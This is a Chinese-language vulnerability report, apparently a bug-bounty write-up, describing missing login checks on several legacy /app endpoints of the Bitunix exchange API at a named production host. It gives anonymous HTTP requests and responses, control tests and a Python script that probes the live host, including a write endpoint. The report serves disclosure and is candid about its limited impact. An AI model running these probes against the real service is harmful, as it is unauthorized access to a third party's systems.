# Bitunix legacy /app 命名空间逐 handler 缺登录门

## 0. 结论
宿主 `api.unixcrypto.net`（Bitunix 白标实例；主站 `api.bitunix.com` 同后端同路径）的 legacy App 内层命名空间 `/app/*` 中，多个私有 handler 的登录门实现为「只有请求带了 Token 才校验」，完全匿名时直接进入业务层。可匿名读取 KYC 提现授权分级配置、执行安全操作日志分页查询、匿名调用写语义 handler `change_push`。

与 `futures-toc-core` / `futures-demo` 的「token 存在才校验」同源缺陷。

## 1. 前置条件
- `api.unixcrypto.net:443` 可达（白标实例；`api.bitunix.com` 同路径为备）。
- 无需账号 / Token / Cookie / 认证头。
- 本机若有 TUN / fake-IP / 全局代理：curl 一律 `--noproxy '*'`；python 用 `trust_env=False` + `verify=False`，否则可能拿到代理拦截页造成假判。
- 逐发间隔 ≥1.5s。

## 2. 端点 A —— KYC 提现授权分级配置（读）

请求（完全匿名）：

```http
GET /app/user/kyc/withdraw_deposit/auth/list?page=1&pageSize=10 HTTP/1.1
Host: api.unixcrypto.net
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
Accept: application/json, text/plain, */*
```

响应：

```http
HTTP/1.1 200
Server: cloudflare

242B sha16=7e62843067a46b77
{"code":"0","msg":"Success","data":{
  "auth_lv2":{"withdraw":1,"deposit":1,"withdrawLimit":"5000000"},
  "auth_lv1":{"withdraw":1,"deposit":1,"withdrawLimit":"2000000"},
  "no_auth":{"withdraw":1,"deposit":1,"withdrawLimit":"500000"}
},"success":true}
```

同一请求 + 随机 32hex Token（关键反证）：

```http
GET /app/user/kyc/withdraw_deposit/auth/list?page=1&pageSize=10 HTTP/1.1
Host: api.unixcrypto.net
Token: <随机32hex>
```

```json
HTTP/1.1 200  77B sha16=ecf6022e822d71cb
{"code":"10002","msg":"Invalid or expired token","data":null,"success":false}
```

判读：匿名能读、带任意 Token 反而被拒 ⇒ 该 handler 的登录门只在「Token 存在」分支生效，缺门是 handler 自身的实现缺陷，不是统一兜底，也不是 WAF 返回的伪造 200。

## 3. 端点 B —— 安全操作日志列表（读）

```http
GET /app/user/security/operate/log/list_page?page=1&pageSize=10 HTTP/1.1
Host: api.unixcrypto.net
```

```json
HTTP/1.1 200  193B sha16=be7d673cefd3f9b4
{"code":"0","msg":"Success","data":{
  "records":[],"total":0,"size":10,"current":1,"orders":[],
  "optimizeCountSql":true,"searchCount":true,
  "maxLimit":null,"countId":null,"pages":0
},"success":true}
```

- 返回 MyBatis-Plus 分页对象 ⇒ 匿名已进入业务查询层。
- 匿名时无用户上下文，`records` 为空；自控新账号查询同样为空。
- `?userId=<uid>` / `?uid=<uid>` 注入后响应逐字节同形（193B/be7d673cefd3f9b4）⇒ 身份参数不被消费，未取得他人日志。
- 带随机 Token → 10002（77B/ecf6022e822d71cb）。

## 4. 端点 C —— 写语义 handler（写）

```http
POST /app/push/user/change_push HTTP/1.1
Host: api.unixcrypto.net
Content-Type: application/json

{}
```

```json
HTTP/1.1 200  55B sha16=a6ecd673495ca5fb
{"code":"0","msg":"Success","data":null,"success":true}
```

- 空体即 code0 Success；带随机 Token → 10002。
- 空体无合法字段，未验证是否产生持久化状态变更 ⇒ 不主张已篡改任何用户的推送设置。

## 5. 阴性对照（证明「逐 handler 而非统一兜底」）

以下同命名空间端点匿名请求（均 `?page=1&pageSize=10`）：

```
GET /app/user/device/list
GET /app/user/login/history/list_page
GET /app/push/config/list
GET /app/user/security/status
```

一律：

```json
HTTP/1.1 200  66B sha16=f0be1d2a8a653e81
{"code":"10002","msg":"Not logged-in","data":null,"success":false}
```

⇒ 同一命名空间下登录门是逐 handler 判定的，A/B/C 三个 handler 的缺门不是全局兜底策略。

通道正控（非本缺陷端点）：匿名 `GET /futures-toc-core/api/private/v1/stop-profit-loss/pending` → 200/36B sha16=0e60339639f68064 code10021，证明出口链路与应用本身可用。

## 6. 证伪条件
- 三个缺门端点在「无 Token」与「随机 Token」两态下回包同形，或均回 10002/10021 ⇒ 缺门不成立。
- `device/list` 等四个对照端点匿名回 code0 数据 ⇒ 「有门」判定反了，需重新判层。
- 实测均未出现。

## 7. 影响边界（如实）
1. KYC 口返回的是**分级配置**（等级 → 提现/充值开关与限额 500K / 2M / 5M），未取得任何用户的身份或 KYC 材料。
2. 操作日志口匿名可执行分页查询，但 `records` 为空；`userId`/`uid` 注入无效，未取得他人日志。
3. `change_push` 空体无合法字段，未验证持久化变更，故不主张已篡改用户推送设置。
4. 结构性结论：legacy `/app` 命名空间存在逐 handler 缺失登录门的私有读/写端点，匿名可抵达业务层。

## 8. 与相邻条目的边界
- `bitunix-api-app-前缀透传移动端私有面…`（KB 负向，api.bitunix.com 的 `/app/api/private/**` 透传前缀）：补全 DTO 后一律回 10002。那是另一套路径结构与另一台宿主，**不能**用来否定本条；本条路径形如 `/app/<module>/<handler>`，无 `api/private/v1` 段。
- `futures-toc-core` / `futures-demo` 的 `user/setting/edit` 缺门条目：同源根因（Token 存在才校验），不同命名空间与端点。

## 9. 复现脚本骨架（python）

```python
import requests, hashlib, json, time

BASE = "https://api.unixcrypto.net"
S = requests.Session(); S.trust_env = False
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def probe(method, path, tok=None, body=None):
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*"}
    if tok: h["Token"] = tok
    r = S.request(method, BASE + path, headers=h, data=body,
                  verify=False, timeout=20)
    b = r.content
    print(method, path, r.status_code, len(b),
          hashlib.sha256(b).hexdigest()[:16], b[:300].decode("utf-8", "replace"))
    time.sleep(1.6)

probe("GET",  "/app/user/kyc/withdraw_deposit/auth/list?page=1&pageSize=10")
probe("GET",  "/app/user/kyc/withdraw_deposit/auth/list?page=1&pageSize=10", tok="<随机32hex>")
probe("GET",  "/app/user/security/operate/log/list_page?page=1&pageSize=10")
probe("POST", "/app/push/user/change_push", body="{}")
# 阴性对照
for p in ["/app/user/device/list", "/app/user/login/history/list_page",
          "/app/push/config/list", "/app/user/security/status"]:
    probe("GET", p + "?page=1&pageSize=10")
```

判据：A 回 code0 + data 含 auth_lv1/lv2/no_auth；A 带 Token 回 10002；B 回 code0 分页对象；C 回 code0；四个对照全回 10002。